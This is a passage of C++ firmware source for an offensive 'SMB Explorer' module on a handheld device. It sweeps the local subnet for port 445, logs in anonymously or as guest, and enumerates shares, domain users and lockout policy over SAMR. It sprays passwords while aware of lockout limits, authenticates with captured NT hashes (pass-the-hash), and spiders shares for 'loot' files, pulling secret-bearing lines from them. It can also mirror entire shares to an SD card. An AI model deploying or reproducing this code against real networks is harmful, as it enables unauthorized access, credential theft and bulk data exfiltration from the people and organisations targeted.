    int dot=nameLower.lastIndexOf('.');
    if(dot<0) return (*filterOn)[N];                         // no extension
    for(int i=0;i<N;i++) if(nameLower.endsWith(SPIDER_EXTS[i])) return (*filterOn)[i];
    return false;                                            // unlisted extension
}
static inline bool smbAbort(){ board().input->update(); return board().input->next()==Nav::BACK; }

// recursive spider -> /evil/smb/spider_<share>.txt + loot_<share>.txt (V1 smbSpider).
// Iterative heap worklist (stack-safe). BACK aborts. Returns items, -1 on error.
static long smbSpider(Smb2& s, Display& d, const String& share, const String& startPath,
                      String* outPathOut, long* lootOut, const std::vector<uint8_t>* filterOn){
    String outPath="/evil/smb/spider_"+smbSafeName(share)+".txt";
    String lootPath="/evil/smb/loot_"+smbSafeName(share)+".txt";
    if(outPathOut) *outPathOut=outPath;
    fs::File f=storage().open(outPath.c_str(),"w",true);
    if(!f){ s.lastError="sd open fail"; return -1; }
    fs::File lf=storage().open(lootPath.c_str(),"w",true);
    if(lf) lf.printf("# SMB loot  host=%s  share=%s\n", s.host.toString().c_str(), share.c_str());
    f.printf("# SMB spider  host=%s  share=%s  start=\\%s\n", s.host.toString().c_str(), share.c_str(), startPath.c_str());
    d.clear(color::Black);
    d.fillRect(0,0,d.width(),lay::px(d,16),theme().taskbarBg);
    d.setText(theme().taskbarText,theme().taskbarBg,lay::body(d)); d.text(lay::px(d,3),lay::px(d,3),"SPIDER");
    d.setText(color::White,color::Black,lay::body(d)); d.text(lay::px(d,3),lay::px(d,18),(share+"\\"+startPath).substring(0,lay::fit(40,d.width()/6)).c_str()); d.flush();
    const long MAX_ENTRIES=50000; const int MAX_DEPTH=40;
    std::vector<String> stack; stack.push_back(startPath);
    long count=0,dirs=0,loot=0,peeked=0; uint32_t lastDraw=0; bool aborted=false;
    try {
    while(!stack.empty()){
        String dir=stack.back(); stack.pop_back();
        int depth=dir.length()?1:0; for(size_t i=0;i<dir.length();i++) if(dir[i]=='\\') depth++;
        std::vector<SmbEntry> entries;
        if(!s.listDir(dir,entries)){ f.printf("[!] \\%s : %s\n", dir.c_str(), s.lastError.c_str()); continue; }
        dirs++;
        std::vector<String> subdirs;
        for(auto& en:entries){
            String full=dir.length()?(dir+"\\"+en.name):en.name;
            if(en.isDir){ f.printf("%s\\\n", full.c_str()); count++; }
            else{
                String nl=en.name; nl.toLowerCase();
                if(smbSpiderKeep(nl,filterOn)){
                    f.printf("%s\t%llu\n", full.c_str(),(unsigned long long)en.size); count++;
                    if(lf && smbLootMatch(nl)){ lf.printf("%s\t%llu\n", full.c_str(),(unsigned long long)en.size); loot++;
                        // V1 smbLootPeek: extract secret-bearing lines from texty loot (<=40 files).
                        if(peeked<40 && en.size>0 && smbLootTexty(nl)){ smbLootPeek(s, full, en.size, lf); peeked++; } }
                }
            }
            if(en.isDir && depth<MAX_DEPTH && stack.size()+subdirs.size()<1500) subdirs.push_back(full);
            if(count>=MAX_ENTRIES){ aborted=true; break; }
        }
        if(aborted){ f.println("# stopped: entry cap reached"); break; }
        for(int i=(int)subdirs.size()-1;i>=0;i--) stack.push_back(subdirs[i]);
        if(millis()-lastDraw>180){
            d.fillRect(lay::px(d,2),lay::px(d,50),d.width()-lay::px(d,4),lay::px(d,50),color::Black);
            d.setText(color::White,color::Black,lay::title(d));
            d.text(lay::px(d,8),lay::px(d,54),("dirs  "+String(dirs)).c_str());
            d.text(lay::px(d,8),lay::px(d,68),("items "+String(count)).c_str());
            d.setText(color::Green,color::Black,lay::title(d));
            d.text(lay::px(d,8),lay::px(d,82),("loot  "+String(loot)).c_str());
            d.flush(); lastDraw=millis();
        }
        if(smbAbort()){ f.println("# aborted by user"); aborted=true; break; }
    }
    } catch(...) { f.println("# stopped: out of memory (partial)"); aborted=true; }
    f.printf("# done: %ld items in %ld dir(s), %ld loot%s\n", count, dirs, loot, aborted?" (partial)":"");
    f.close();
    if(lf){ lf.printf("# %ld loot item(s)%s\n", loot, aborted?" (partial)":""); lf.close(); }
    if(lootOut) *lootOut=loot;
    smbLog("SPIDER "+s.host.toString()+" "+share+"\\"+startPath+" -> "+String(count)+" items, "+String(loot)+" loot"+(aborted?" (partial)":""));
    return count;
}

// recursive mirror -> /evil/smb/mirror/<share>/... (V1 smbMirror). 10MB/file cap.
// BACK aborts. Returns files written, bytesK/skip via out-params.
static long smbMirror(Smb2& s, Display& d, const String& share, const String& startPath,
                      uint64_t maxSize, String* rootOut, long* bytesKOut, long* skipOut){
    String base="/evil/smb/mirror/"+smbSafeName(share);
    if(rootOut) *rootOut=base;
    d.clear(color::Black);
    d.fillRect(0,0,d.width(),lay::px(d,16),theme().taskbarBg);
    d.setText(theme().taskbarText,theme().taskbarBg,lay::body(d)); d.text(lay::px(d,3),lay::px(d,3),"MIRROR");
    d.setText(color::White,color::Black,lay::body(d)); d.text(lay::px(d,3),lay::px(d,18),(share+"\\"+startPath).substring(0,lay::fit(40,d.width()/6)).c_str()); d.flush();
    const int MAX_DEPTH=40;
    std::vector<String> stack; stack.push_back(startPath);
    long files=0,skipped=0; long long bytes=0; uint32_t lastDraw=0; bool aborted=false;
    try {
    while(!stack.empty() && !aborted){
        String dir=stack.back(); stack.pop_back();
        int depth=dir.length()?1:0; for(size_t i=0;i<dir.length();i++) if(dir[i]=='\\') depth++;
        std::vector<SmbEntry> entries;
        if(!s.listDir(dir,entries)) continue;
        std::vector<String> subdirs;
        for(auto& en:entries){
            String full=dir.length()?(dir+"\\"+en.name):en.name;
            if(en.isDir){ if(depth<MAX_DEPTH && stack.size()+subdirs.size()<1500) subdirs.push_back(full); }
            else{
                uint8_t fid[16]; uint64_t sz=0;
                if(s.create(full,false,fid,&sz)){
                    if(maxSize && sz>maxSize){ skipped++; s.closeFid(fid); }
                    else{
                        String sdRel=full; sdRel.replace('\\','/');
                        fs::File of=storage().open((base+"/"+sdRel).c_str(),"w",true);
                        uint32_t ioN=0; uint8_t* io=of?smbIoAlloc(ioN):nullptr;
                        if(of && io){ uint64_t off=0; bool ok=true;
                            while(off<sz){ uint32_t want=(sz-off>ioN)?ioN:(uint32_t)(sz-off);
                                int n=s.readChunk(fid,off,want,io); if(n<=0){ ok=(n==0); break; } of.write(io,n); off+=n; }
                            of.close(); if(ok){ files++; bytes+=off; } }
                        else if(of) of.close();
                        free(io);
                        s.closeFid(fid);
                    }
                }
            }
            if(millis()-lastDraw>180){
                d.fillRect(lay::px(d,2),lay::px(d,50),d.width()-lay::px(d,4),lay::px(d,50),color::Black);
                d.setText(color::White,color::Black,lay::title(d));
                d.text(lay::px(d,8),lay::px(d,54),("files "+String(files)).c_str());
                d.text(lay::px(d,8),lay::px(d,68),("size  "+String((long)(bytes/1024))+"KB").c_str());
                d.setText(color::DarkGray,color::Black,lay::title(d));
                d.text(lay::px(d,8),lay::px(d,82),("skip  "+String(skipped)).c_str());
                d.flush(); lastDraw=millis();
            }
            if(smbAbort()){ aborted=true; break; }
        }
        for(int i=(int)subdirs.size()-1;i>=0;i--) stack.push_back(subdirs[i]);
    }
    } catch(...) { aborted=true; }
    if(bytesKOut) *bytesKOut=(long)(bytes/1024);
    if(skipOut) *skipOut=skipped;
    smbLog("MIRROR "+s.host.toString()+" "+share+"\\"+startPath+" -> "+String(files)+" files"+(aborted?" (partial)":""));
    return files;
}

// sequential lockout-aware spray (V1 iSpray engine, non-pipelined). Reads
// smb_users.txt x smb_pass.txt if both present, else smb_creds.txt pairs. Honors
// perUserCap(<0 unlimited)/passOuter. Stops at first real logon / BACK / cap. On
// a hit re-auths s so the caller can keep using it. Returns true; *triedOut set.
static bool smbSpraySeq(Smb2& s, Display& d, int perUserCap, bool passOuter,
                        int* triedOut, String* hitOut){
    if(triedOut) *triedOut=0;
    std::vector<String> users, pass;
    std::vector<std::pair<String,String>> pairs;
    bool combo = storage().exists(SMB_USERS_FILE) && storage().exists(SMB_PASS_FILE);
    if(combo){
        fs::File uf=storage().open(SMB_USERS_FILE,"r",false);
        if(uf){ while(uf.available()){ String u=uf.readStringUntil('\n'); u.trim(); if(u.length()&&u[0]!='#') users.push_back(u);} uf.close(); }
        fs::File pf=storage().open(SMB_PASS_FILE,"r",false);
        if(pf){ while(pf.available()){ String p=pf.readStringUntil('\n'); p.trim(); if(p.length()&&p[0]!='#') pass.push_back(p);} pf.close(); }
        if(users.empty()||pass.empty()) combo=false;
    }
    if(!combo){
        fs::File f=storage().open(SMB_CREDS_FILE,"r",false);
        if(f){ while(f.available() && (int)pairs.size()<SMB_SPRAY_MAXTRIES){ String line=f.readStringUntil('\n'); line.trim();
            if(line.length()==0||line[0]=='#') continue; int c=line.indexOf(':');
            String u=(c<0)?line:line.substring(0,c); String p=(c<0)?"":line.substring(c+1); u.trim();
            if(u.length()) pairs.push_back(std::make_pair(u,p)); } f.close(); }
    }
    long total = combo ? (long)users.size()*(long)pass.size() : (long)pairs.size();
    if(total>SMB_SPRAY_MAXTRIES) total=SMB_SPRAY_MAXTRIES;
    if(combo && perUserCap>=0){ long cap=(long)perUserCap*(long)users.size(); if(total>cap) total=cap; }
    if(total==0){ s.lastError="no creds file"; return false; }
    IPAddress ip=s.host;
    d.clear(color::Black);
    d.fillRect(0,0,d.width(),lay::px(d,16),theme().taskbarBg);
    d.setText(theme().taskbarText,theme().taskbarBg,lay::body(d)); d.text(lay::px(d,3),lay::px(d,3),"SPRAY");
    d.setText(color::Gray,theme().taskbarBg,lay::body(d)); d.text(d.width()-d.textWidth("DEL:abort")-lay::px(d,3),lay::px(d,3),"DEL:abort"); d.flush();
    int tried=0; bool found=false,aborted=false; String winCred,lastCred; uint32_t lastUi=0;
    for(long k=0;k<total && !found && !aborted;k++){
        String u,p;
        if(combo){ int nu=(int)users.size(), np=(int)pass.size();
            if(passOuter){ u=users[k%nu]; p=pass[k/nu]; } else { u=users[k/np]; p=pass[k%np]; } }
        else { u=pairs[k].first; p=pairs[k].second; }
        if(!s.cli.connected()){ s.close(); if(!s.connect(ip)||!s.negotiate()){ s.lastError="reconnect fail"; break; } }
        tried++; lastCred=u+":"+p;
        bool ok=s.authenticateUser(u,p);
        if(ok){ found=true; winCred=u+":"+p;
            if(hitOut) *hitOut=lastCred;
            fs::File hf=storage().open(SMB_HITS_FILE,"a",true); if(hf){ hf.printf("%s\t%s\n", ip.toString().c_str(), lastCred.c_str()); hf.close(); }
            smbLog("HIT "+ip.toString()+" "+lastCred);
        }
        if(found || millis()-lastUi>80){
            d.fillRect(lay::px(d,2),lay::px(d,40),d.width()-lay::px(d,4),lay::px(d,66),color::Black);
            d.setText(color::White,color::Black,lay::title(d));
            String t="try "+String(tried)+" / "+String((int)total);
            d.text((d.width()-d.textWidth(t.c_str()))/2,lay::px(d,46),t.c_str());
            d.setText(color::Green,color::Black,lay::title(d));
            String cc=lastCred; if(cc.length()>24) cc=".."+cc.substring(cc.length()-22);
            d.text((d.width()-d.textWidth(cc.c_str()))/2,lay::px(d,66),cc.c_str());
            int bw=d.width()-lay::px(d,40); d.drawRect(lay::px(d,20),lay::px(d,88),bw,lay::px(d,9),color::DarkGray);
            d.fillRect(lay::px(d,21),lay::px(d,89),(int)((long)(bw-lay::px(d,2))*tried/(total>0?total:1)),lay::px(d,7),color::Green);
            d.flush(); lastUi=millis();
        }
        if(smbAbort()) aborted=true;
    }
    if(triedOut) *triedOut=tried;
    if(found){ s.close(); if(s.connect(ip)&&s.negotiate()){ int c=winCred.indexOf(':'); s.authenticateUser(winCred.substring(0,c), winCred.substring(c+1)); } return true; }
    return false;
}

}  // namespace smb2v

class SmbExplorerModule : public Module {
 public:
  const char* name() const override { return "SMB Explorer"; }
  uint32_t    caps() const override { return CAP_WIFI | CAP_SD; }
  uint16_t    heapBudgetK() const override { return 36; }

  bool enter(Context& ctx) override {
    radio().acquire(Radio::WIFI);
    hosts_.clear(); hostNames_.clear(); sel_ = 0; st_ = LIST;
    if (WiFi.status() != WL_CONNECTED || WiFi.localIP().toString() == "0.0.0.0") { st_ = NOCONN; draw(ctx); return true; }
    discover(ctx);
    return true;
  }

  Tick loop(Context& ctx) override {
    // Text mode only in the typed fields (manual IP, login user/pass) so '.' and
    // '\' reach the buffer; all the list/share/dir states keep arrow-cluster nav.
    board().input->setTextMode(st_ == MANUAL_IP || st_ == LOGIN_USER || st_ == LOGIN_PASS);
    switch (st_) {
      case NOCONN: if (ctx.nav != Nav::NONE) return Tick::DONE; return Tick::CONTINUE;
      case LIST: {
        int n = (int)hosts_.size() + 1;   // + the "<enter IP>" manual entry
        if (ctx.nav == Nav::BACK) return Tick::DONE;
        if (ctx.nav == Nav::UP)     { sel_ = (sel_ - 1 + n) % n; draw(ctx); }
        if (ctx.nav == Nav::DOWN)   { sel_ = (sel_ + 1) % n;     draw(ctx); }
        if (ctx.nav == Nav::SELECT) {
          if (sel_ >= (int)hosts_.size()) { st_ = MANUAL_IP; edit_ = ""; drawInput(ctx, "ENTER IP", "IP address:"); }
          else connectHost(ctx, hosts_[sel_]);
        }
        return Tick::CONTINUE;
      }
      case MANUAL_IP: {
        if (ctx.nav == Nav::BACK) { st_ = LIST; draw(ctx); return Tick::CONTINUE; }
        if (ctx.nav == Nav::SELECT) {
          IPAddress ip; edit_.trim();
          if (!edit_.length()) { st_ = LIST; draw(ctx); return Tick::CONTINUE; }
          if (!ip.fromString(edit_)) { banner(ctx.display, "Bad IP", color::Red); delay(1000); drawInput(ctx, "ENTER IP", "IP address:"); return Tick::CONTINUE; }
          bool have = false; for (auto& h : hosts_) if (h == ip) have = true;
          if (!have) { hosts_.push_back(ip); hostNames_.push_back(""); }
          connectHost(ctx, ip);
          return Tick::CONTINUE;
        }
        if (ctx.key == '\b') { if (edit_.length()) edit_.remove(edit_.length() - 1); drawInput(ctx, "ENTER IP", "IP address:"); }
        else if (ctx.key >= ' ' && ctx.key < 127) { edit_ += ctx.key; drawInput(ctx, "ENTER IP", "IP address:"); }
        return Tick::CONTINUE;
      }
      case SHARES: {
        int n = menuCount();
        if (ctx.nav == Nav::BACK)        { smb_.close(); st_ = LIST; draw(ctx); }
        if (ctx.nav == Nav::UP && n)     { selSh_ = (selSh_ - 1 + n) % n; drawShares(ctx); }
        if (ctx.nav == Nav::DOWN && n)   { selSh_ = (selSh_ + 1) % n;     drawShares(ctx); }
        if (ctx.nav == Nav::SELECT && n) { onShareSel(ctx, selSh_); }
        return Tick::CONTINUE;
      }
      case LOGIN_USER: {
        if (ctx.nav == Nav::BACK) { pendingShare_ = ""; st_ = SHARES; drawShares(ctx); return Tick::CONTINUE; }
        if (ctx.nav == Nav::SELECT) { pendingUser_ = edit_; st_ = LOGIN_PASS; edit_ = ""; drawInput(ctx, "LOGIN", "Password:"); return Tick::CONTINUE; }
        if (ctx.key == '\b') { if (edit_.length()) edit_.remove(edit_.length() - 1); drawInput(ctx, "LOGIN", "User (DOMAIN\\user):"); }
        else if (ctx.key >= ' ' && ctx.key < 127) { edit_ += ctx.key; drawInput(ctx, "LOGIN", "User (DOMAIN\\user):"); }
        return Tick::CONTINUE;
      }
      case LOGIN_PASS: {
        if (ctx.nav == Nav::BACK) { st_ = SHARES; drawShares(ctx); return Tick::CONTINUE; }
        if (ctx.nav == Nav::SELECT) { doLogin(ctx, pendingUser_, edit_); return Tick::CONTINUE; }
        if (ctx.key == '\b') { if (edit_.length()) edit_.remove(edit_.length() - 1); drawInput(ctx, "LOGIN", "Password:"); }
        else if (ctx.key >= ' ' && ctx.key < 127) { edit_ += ctx.key; drawInput(ctx, "LOGIN", "Password:"); }
        return Tick::CONTINUE;
      }
      case VIEW: {
        int n = (int)viewLines_.size();
        // #99: VIEW is reused for host-info, SAMR enum, and (new) the text-file
        // viewer; return to wherever it was opened from (SHARES vs the LS browser).
        if (ctx.nav == Nav::BACK || ctx.nav == Nav::SELECT) {
          st_ = viewBack_;
          if (viewBack_ == LS) drawLs(ctx); else drawShares(ctx);
          return Tick::CONTINUE;
        }
        if (ctx.nav == Nav::UP && viewTop_ > 0) { viewTop_--; drawView(ctx); }
        if (ctx.nav == Nav::DOWN) {
          if (viewTop_ + 1 < n) { viewTop_++; drawView(ctx); }
          else { viewTop_ = 0; drawView(ctx); }   // StickS3 (no UP): DOWN past the bottom wraps to top
        }
        // #99: horizontal pan. The viewer keeps each file line's own breaks (no
        // auto-wrap), so a long line runs off the right edge; LEFT/RIGHT (, and /)
        // slide the 52-col window instead of wrapping (which caused the overlap).
        if (ctx.nav == Nav::LEFT && viewCol_ > 0) { viewCol_ -= 8; if (viewCol_ < 0) viewCol_ = 0; drawView(ctx); }
        if (ctx.nav == Nav::RIGHT) {
          int maxLen = 0; for (auto& s : viewLines_) if ((int)s.length() > maxLen) maxLen = (int)s.length();
          if (viewCol_ + viewCols(ctx.display) < maxLen) { viewCol_ += 8; drawView(ctx); }
        }
        return Tick::CONTINUE;
      }
      case LS: {
        int n = (int)entries_.size() + 2;   // + <spider to SD> / <mirror to SD> rows
        if (ctx.nav == Nav::BACK)      { goUp(ctx); }
        if (ctx.nav == Nav::UP)        { selEn_ = (selEn_ - 1 + n) % n; drawLs(ctx); }
        if (ctx.nav == Nav::DOWN)      { selEn_ = (selEn_ + 1) % n;     drawLs(ctx); }
        if (ctx.nav == Nav::SELECT) {
          if (selEn_ == 0) { spiderFilter_.assign(smb2v::smbSpiderExtCount() + 1, 1); pickSel_ = 0; st_ = SPIDER_PICK; drawSpiderPick(ctx); }
          else if (selEn_ == 1) { doMirror(ctx); }
          else { onEntry(ctx, entries_[selEn_ - 2]); }
        }
        return Tick::CONTINUE;
      }
      case PTH: {
        int n = (int)hashUsers_.size();
        if (ctx.nav == Nav::BACK) { st_ = SHARES; drawShares(ctx); return Tick::CONTINUE; }
        if (ctx.nav == Nav::UP && n)   { pthSel_ = (pthSel_ - 1 + n) % n; drawPth(ctx); }
        if (ctx.nav == Nav::DOWN && n) { pthSel_ = (pthSel_ + 1) % n;     drawPth(ctx); }
        if (ctx.nav == Nav::SELECT && n) { doPth(ctx); }
        return Tick::CONTINUE;
      }
      case FILE_ACT: {
        // #99: 3 actions now -> View (text) / Download to SD / Back.
        if (ctx.nav == Nav::BACK) { st_ = LS; drawLs(ctx); return Tick::CONTINUE; }
        if (ctx.nav == Nav::UP)   { fileSel_ = (fileSel_ + 2) % 3; drawFileAct(ctx); }
        if (ctx.nav == Nav::DOWN) { fileSel_ = (fileSel_ + 1) % 3; drawFileAct(ctx); }
        if (ctx.nav == Nav::SELECT) {
          if (fileSel_ == 0) { viewFile(ctx, fileEntry_); }        // read into memory, show text
          else if (fileSel_ == 1) { st_ = LS; download(ctx, fileEntry_); }
          else { st_ = LS; drawLs(ctx); }
        }
        return Tick::CONTINUE;
      }
      case SPIDER_PICK: {
        int N = smb2v::smbSpiderExtCount(); int total = N + 3;
        if (ctx.nav == Nav::BACK) { st_ = LS; drawLs(ctx); return Tick::CONTINUE; }
        if (ctx.nav == Nav::UP)   { pickSel_ = (pickSel_ - 1 + total) % total; drawSpiderPick(ctx); }
        if (ctx.nav == Nav::DOWN) { pickSel_ = (pickSel_ + 1) % total;         drawSpiderPick(ctx); }
        if (ctx.nav == Nav::SELECT) {
          if (pickSel_ == 0) { bool a = true; for (int i = 0; i < N + 1; ++i) if (!spiderFilter_[i]) { a = false; break; }
            uint8_t v = a ? 0 : 1; for (int i = 0; i < N + 1; ++i) spiderFilter_[i] = v; drawSpiderPick(ctx); }
          else if (pickSel_ >= 1 && pickSel_ <= N) { spiderFilter_[pickSel_ - 1] ^= 1; drawSpiderPick(ctx); }
          else if (pickSel_ == N + 1) { spiderFilter_[N] ^= 1; drawSpiderPick(ctx); }
          else { doSpider(ctx); }
        }
        return Tick::CONTINUE;
      }
    }
    return Tick::CONTINUE;
  }

  void exit(Context& ctx) override { (void)ctx; board().input->setTextMode(false); smb_.close(); radio().release(); }

 private:
  enum St { NOCONN, LIST, MANUAL_IP, SHARES, LS, LOGIN_USER, LOGIN_PASS, VIEW,
            PTH, FILE_ACT, SPIDER_PICK };

  void chrome(Display& d, const char* sub) {
    d.fillRect(0, 0, d.width(), lay::px(d, 16), theme().taskbarBg);
    d.setText(theme().taskbarText, theme().taskbarBg, lay::body(d)); d.text(lay::px(d, 3), lay::px(d, 3), "SMB EXPLORER");
    d.setText(color::Gray, theme().taskbarBg, lay::body(d)); d.text(d.width() - d.textWidth(sub) - lay::px(d, 3), lay::px(d, 3), sub);
  }
  void banner(Display& d, const char* msg, Color c) {
    d.fillRect(0, lay::px(d, 48), d.width(), lay::px(d, 20), color::Black);
    d.setText(c, color::Black, lay::title(d)); d.text(lay::px(d, 8), lay::px(d, 50), msg); d.flush();
  }
  // V1 smbMsg: two centered lines (l1 white, l2 green) with optional hold.
  void notice(Display& d, const String& l1, const String& l2, int ms) {
    d.clear(color::Black); chrome(d, "");
    d.setText(color::White, color::Black, lay::title(d));
    d.text((d.width() - d.textWidth(l1.c_str())) / 2, lay::px(d, 56), l1.c_str());
    if (l2.length()) { d.setText(color::Green, color::Black, lay::title(d));
      d.text((d.width() - d.textWidth(l2.c_str())) / 2, lay::px(d, 76), l2.c_str()); }
    d.flush(); if (ms) delay(ms);
  }

  // V1 drawScan: centered "phase cur / total", a green progress bar, and a
  // centered green "hosts: N" counter, redrawn per step.
  void drawScan(Display& d, const char* phase, long cur, long total) {
    d.fillRect(lay::px(d, 2), lay::px(d, 40), d.width() - lay::px(d, 4), lay::px(d, 60), color::Black);
    d.setText(color::White, color::Black, lay::title(d));
    String line = String(phase) + " " + String(cur) + " / " + String(total);
    d.text((d.width() - d.textWidth(line.c_str())) / 2, lay::px(d, 54), line.c_str());
    int bx = lay::px(d, 20), bw = d.width() - lay::px(d, 40), by = lay::px(d, 70), bh = lay::px(d, 9);
    d.drawRect(bx, by, bw, bh, color::DarkGray);
    d.fillRect(bx + lay::px(d, 1), by + lay::px(d, 1), bw - lay::px(d, 2), bh - lay::px(d, 2), color::Black);
    int fw = total > 0 ? (int)((long)(bw - lay::px(d, 2)) * cur / total) : 0;
    if (fw < 0) fw = 0; if (fw > bw - lay::px(d, 2)) fw = bw - lay::px(d, 2);
    if (fw > 0) d.fillRect(bx + lay::px(d, 1), by + lay::px(d, 1), fw, bh - lay::px(d, 2), color::Green);
    d.setText(color::Green, color::Black, lay::title(d));
    String h = "hosts: " + String((int)hosts_.size());
    d.text((d.width() - d.textWidth(h.c_str())) / 2, lay::px(d, 84), h.c_str());
    d.flush();
  }

  void discover(Context& ctx) {
    Display& d = ctx.display;
    IPAddress net = WiFi.localIP(); net[3] = 0;
    d.clear(color::Black); chrome(d, "arp");
    esp_netif_t* sta = esp_netif_get_handle_from_ifkey("WIFI_STA_DEF");
    struct netif* nif = sta ? (struct netif*)esp_netif_get_netif_impl(sta) : nullptr;
    std::vector<IPAddress> live;
    if (nif) {
      for (int i = 1; i <= 254; ++i) { arpsweep::request(nif, net[0], net[1], net[2], i);
        if (i % 8 == 0 || i == 254) drawScan(d, "arp sweep", i, 254);
        vTaskDelay(pdMS_TO_TICKS(8)); }
      for (int i = 1; i <= 254; ++i) {
        if (arpsweep::resolved(nif, net[0], net[1], net[2], i)) live.push_back(IPAddress(net[0], net[1], net[2], i)); }
    }
    for (size_t k = 0; k < live.size(); ++k) {
      drawScan(d, "check 445", (long)k + 1, (long)live.size());
      WiFiClient c; if (c.connect(live[k], 445, 400)) { hosts_.push_back(live[k]); c.stop(); }
    }
    fs::File hf = storage().open("/evil/smb/hosts.txt", "r", false);
    if (hf) { while (hf.available()) { String l = hf.readStringUntil('\n'); l.trim();
        if (l.length() == 0 || l[0] == '#') continue; IPAddress ip;
        if (ip.fromString(l)) { bool have = false; for (auto& h : hosts_) if (h == ip) have = true; if (!have) hosts_.push_back(ip); } }
      hf.close(); }
    smb2v::smbLog("DISCOVER " + net.toString() + "/24 -> " + String((int)hosts_.size()) + " host(s) with 445");
    // identify: one quick NTLM round per host to read its computer name (V1).
    hostNames_.assign(hosts_.size(), "");
    for (size_t i = 0; i < hosts_.size(); ++i) {
      drawScan(d, "identify", (long)i + 1, (long)hosts_.size());
      hostNames_[i] = smb2v::smbIdentify(hosts_[i]);
    }
    draw(ctx);
  }

  // ---- SELECT host: connect + negotiate + authenticate + enum shares ----
  void connectHost(Context& ctx, IPAddress t) {
    Display& d = ctx.display;
    curTarget_ = t;
    d.clear(color::Black); chrome(d, "smb2");
    d.setText(color::White, color::Black, lay::title(d)); d.text(lay::px(d, 5), lay::px(d, 24), t.toString().c_str());
    smb_.close();
    banner(d, "Connecting...", color::White);
    if (!smb_.connect(t, 445, 2000) || !smb_.negotiate()) { banner(d, "No SMB2", color::Red); delay(1200); st_ = LIST; draw(ctx); return; }
    banner(d, "Authenticating...", color::White);
    if (!smb_.authenticate()) { banner(d, "Auth failed", color::Red);
      smb2v::smbLog("AUTH " + t.toString() + " refused (anon+guest)");
      delay(1200); smb_.close(); st_ = LIST; draw(ctx); return; }
    smb2v::smbLog("AUTH " + t.toString() + " ok (" + (smb_.authMode_guest ? "guest" : "anon") + ") dialect=" + String(smb_.dialect, HEX));
    banner(d, smb_.authMode_guest ? "Guest OK" : "Anonymous OK", color::Green); delay(600);
    if (!enumShares(ctx)) { st_ = LIST; draw(ctx); return; }
    smb2v::smbLog("SHARES " + t.toString() + " -> " + String((int)shares_.size()));
    d.clear(color::Black); chrome(d, "please wait"); d.flush();
    probeShares(ctx);
    st_ = SHARES; selSh_ = 0; drawShares(ctx);
  }

  // probe which shares the current identity can open; sets shareLock_ (1 = $-share
  // or access denied) which drawShares renders as a red LOCK tag (V1 probeShares).
  void probeShares(Context& ctx) {
    Display& d = ctx.display;
    shareLock_.assign(shares_.size(), 0);
    for (size_t i = 0; i < shares_.size(); ++i) {
      d.fillRect(lay::px(d, 2), lay::px(d, 48), d.width() - lay::px(d, 4), lay::px(d, 24), color::Black);
      d.setText(color::White, color::Black, lay::title(d));
      d.text(lay::px(d, 8), lay::px(d, 54), ("checking access " + String((int)i + 1) + "/" + String((int)shares_.size())).c_str()); d.flush();
      if (shares_[i].endsWith("$")) { shareLock_[i] = 1; continue; }
      shareLock_[i] = smb_.treeConnect(shares_[i]) ? 0 : 1;
      if (!shareLock_[i]) smb_.treeDisconnect();
    }
  }

  bool enumShares(Context& ctx) {
    Display& d = ctx.display;
    banner(d, "Enum shares...", color::White);
    shares_.clear();
    if (!smb2v::smbEnumShares(smb_, shares_) || shares_.empty()) {
      banner(d, shares_.empty() ? "No shares" : "Enum failed", color::Red); delay(1200); smb_.close(); return false;
    }
    return true;
  }

  // SHARES menu = real shares, then the V1 action rows (7, same order as V1).
  int menuCount() const { return (int)shares_.size() + 7; }
  void onShareSel(Context& ctx, int i) {
    int ns = (int)shares_.size();
    if (i < ns) { openShare(ctx, shares_[i]); return; }
    switch (i - ns) {
      case 0: hostInfo(ctx);  break;   // <host info>
      case 1: runEnum(ctx);   break;   // <enum users/policy>
      case 2: pendingShare_ = ""; st_ = LOGIN_USER; edit_ = ""; drawInput(ctx, "LOGIN", "User (DOMAIN\\user):"); break;  // <login user/pass>
      case 3: runPth(ctx);    break;   // <pass the hash>
      case 4: runSpray(ctx);  break;   // <creds spray>
      case 5: runReport(ctx); break;   // <report+matrix>
      case 6: rescan(ctx);    break;   // <rescan hosts>
    }
  }

  // <host info>: identity, name/domain, dialect, signing (V1 smbHostInfo).
  void hostInfo(Context& ctx) {
    viewLines_.clear(); viewTop_ = 0; viewCol_ = 0;
    viewLines_.push_back("host:   " + curTarget_.toString());
    viewLines_.push_back("name:   " + (smb_.targetName.length() ? smb_.targetName : String("(unknown)")));
    viewLines_.push_back("domain: " + (smb_.targetDomain.length() ? smb_.targetDomain : String("(unknown)")));
    viewLines_.push_back("dialect: SMB " + smb2v::smbDialectStr(smb_.dialect));
    viewLines_.push_back(String("signing: ") + (smb_.signingRequired ? "required" : "optional"));
    viewLines_.push_back("identity: " + smb2v::smbIdentityStr(smb_));
    viewBack_ = SHARES; st_ = VIEW; drawView(ctx);
  }

  // <enum users/policy>: SAMR domain/SID, pwd+lockout policy, user list (V1).
  void runEnum(Context& ctx) {
    banner(ctx.display, "SAMR query...", color::White);
    smb2v::SamrResults R;
    if (!smb2v::smbSamrEnum(smb_, R, false)) { notice(ctx.display, "Enum failed", smb_.lastError, 2200); drawShares(ctx); return; }
    // feed real users (skip '$' machine accounts) to the spray wordlist (V1).
    int fed = R.users.size() ? smb2v::smbFeedUsersFromEnum(R.users) : 0;
    viewLines_.clear(); viewTop_ = 0; viewCol_ = 0;
    viewLines_.push_back("Domain: " + (R.domainName.length() ? R.domainName : String("?")));
    viewLines_.push_back("SID: " + (R.domainSid.length() ? R.domainSid : String("?")));
    viewLines_.push_back("MinPwdLen: " + String(R.minPwdLen) + "  Hist: " + String(R.pwdHistory));
    if (R.lockoutThreshold == 0) viewLines_.push_back("Lockout: DISABLED (spray free)");
    else viewLines_.push_back("Lockout: thr " + String(R.lockoutThreshold) + "  win " + String(R.lockoutWindowMin) + "m");
    viewLines_.push_back("Users: " + String((int)R.users.size()) + (fed ? ("  fed->SD " + String(fed)) : ""));
    viewLines_.push_back("---- accounts ----");
    for (auto& u : R.users) viewLines_.push_back(String((unsigned)u.first) + "  " + u.second);
    viewBack_ = SHARES; st_ = VIEW; drawView(ctx);
  }

  // <pass the hash>: load captured NT hashes from SD, pick one, authenticate (V1).
  void runPth(Context& ctx) {
    smb2v::smbEnsureHashesTemplate();
    hashUsers_.clear(); hashVals_.clear();
    fs::File f = storage().open(SMB_HASHES_FILE, "r", false);
    if (f) { while (f.available() && hashUsers_.size() < 200) { String ln = f.readStringUntil('\n'); String u, h;
        if (smb2v::smbParseHashLine(ln, u, h)) { hashUsers_.push_back(u); hashVals_.push_back(h); } } f.close(); }
